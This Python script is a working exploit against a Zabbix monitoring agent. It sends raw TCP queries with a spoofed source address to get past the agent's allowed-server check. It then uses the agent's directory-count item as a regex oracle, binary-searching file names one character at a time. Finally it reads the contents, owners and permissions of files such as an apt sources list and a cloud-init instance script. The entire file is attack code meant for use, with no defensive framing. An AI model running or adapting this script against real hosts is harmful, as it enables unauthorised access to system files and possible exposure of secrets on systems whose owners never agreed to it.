#!/usr/bin/env python3
import json
import os
import re
import string
import time

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))
INST = "/var/lib/cloud/instances/408ae64c-97fe-4246-b538-e499f4f697c9"
CHARS = list(string.ascii_lowercase + string.digits + "._-+")


def raw_q(client, target_ip, key, timeout=2.0):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=1, response_timeout=timeout)
    body = (r.get("response") or {}).get("body")
    return body, r


def q(client, target_ip, key, timeout=2.0):
    b, r = raw_q(client, target_ip, key, timeout=timeout)
    if isinstance(b, str) and len(b) > 6000:
        b = b[:6000] + f"...<truncated total={len(b)}>"
    return b


def emit(tag, **kw):
    print(tag, json.dumps(kw, ensure_ascii=False))


def count(client, target_ip, d, rx):
    b = q(client, target_ip, f"vfs.dir.count[{d},{rx}]")
    if isinstance(b, str) and b.strip().isdigit():
        return int(b.strip()), b
    return None, b


def esc(s):
    return re.escape(s)


def discover_single(client, target_ip, d, maxlen=40):
    # Find basename length by testing ^{L}$ (dir must contain exactly one entry, flat).
    length = None
    for L in range(1, maxlen + 1):
        c, raw = count(client, target_ip, d, f"^{{.{L}}}$")
        if c == 1:
            length = L
            break
    if length is None:
        return None, "length_not_found"
    name = ""
    for i in range(length):
        lo, hi = 0, len(CHARS) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            subset = CHARS[lo:mid + 1]
            alt = "|".join(esc(c) for c in subset)
            rx = f"^{esc(name)}({alt}).*$"
            c, raw = count(client, target_ip, d, rx)
            if c is None:
                return None, f"oracle_error at pos {i}: {raw[:200]}"
            if c > 0:
                hi = mid
            else:
                lo = mid + 1
        name += CHARS[lo]
    # verify exact basename exists
    c, raw = count(client, target_ip, d, f"^{esc(name)}$")
    if c != 1:
        return name, f"verify_failed count={c} raw={str(raw)[:200]}"
    return name, "ok"


def main():
    print("=== ZBX_EXTRACT_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    print("OWN_IP", own_ip, "TARGET", target_ip, "SRC", SRC_IP)
    client = RawTCPClient(IFACE, own_ip)
    try:
        # Calibrate regex features (alternation, braces) on /opt (contains "containerd", len 10).
        for rx in (r"^(c|d).*$", r"^.{10}$", r"^(containerd)$"):
            c, raw = count(client, target_ip, "/opt", rx)
            emit("CALIB", regex=rx, count=c, raw=raw)

        # Read apt sources.list.d single file; first try common candidates, then extract name.
        apt_dir = "/etc/apt/sources.list.d"
        apt_name = None
        for cand in (
            "repo.zabbix.list", "repo_zabbix.list", "repo-zabbix.list",
            "zabbix_official.list", "official.zabbix.list", "apt.zabbix.list",
            "packages.zabbix.list", "repo.zabbix.com.list", "repo_zabbix_com.list",
            "www.zabbix.list", "zabbix.com.list", "zabbix-list.list",
        ):
            b = q(client, target_ip, f"vfs.file.contents[{apt_dir}/{cand}]")
            if isinstance(b, str) and "No such file" not in b:
                emit("APT_CAND", name=cand, body=b)
                apt_name = cand
                break
        if apt_name is None:
            name, st = discover_single(client, target_ip, apt_dir)
            emit("APT_NAME", name=name, status=st)
            if name:
                b = q(client, target_ip, f"vfs.file.contents[{apt_dir}/{name}]")
                p = q(client, target_ip, f"vfs.file.permissions[{apt_dir}/{name}]")
                emit("APT_FILE", name=name, perms=p, body=b)
                apt_name = name

        # Discover the single entry in cloud-init instance scripts dir, then read it if possible.
        scripts_dir = f"{INST}/scripts"
        name, st = discover_single(client, target_ip, scripts_dir)
        emit("SCRIPT_NAME", name=name, status=st)
        if name:
            p = q(client, target_ip, f"vfs.file.permissions[{scripts_dir}/{name}]")
            uid = q(client, target_ip, f"vfs.file.owner[{scripts_dir}/{name},user,id]")
            gid = q(client, target_ip, f"vfs.file.owner[{scripts_dir}/{name},group,id]")
            b = q(client, target_ip, f"vfs.file.contents[{scripts_dir}/{name}]")
            emit("SCRIPT_FILE", name=name, perms=p, uid=uid, gid=gid, body=b)
    finally:
        client.close()
    print("=== ZBX_EXTRACT_DONE ===")


if __name__ == "__main__":
    main()
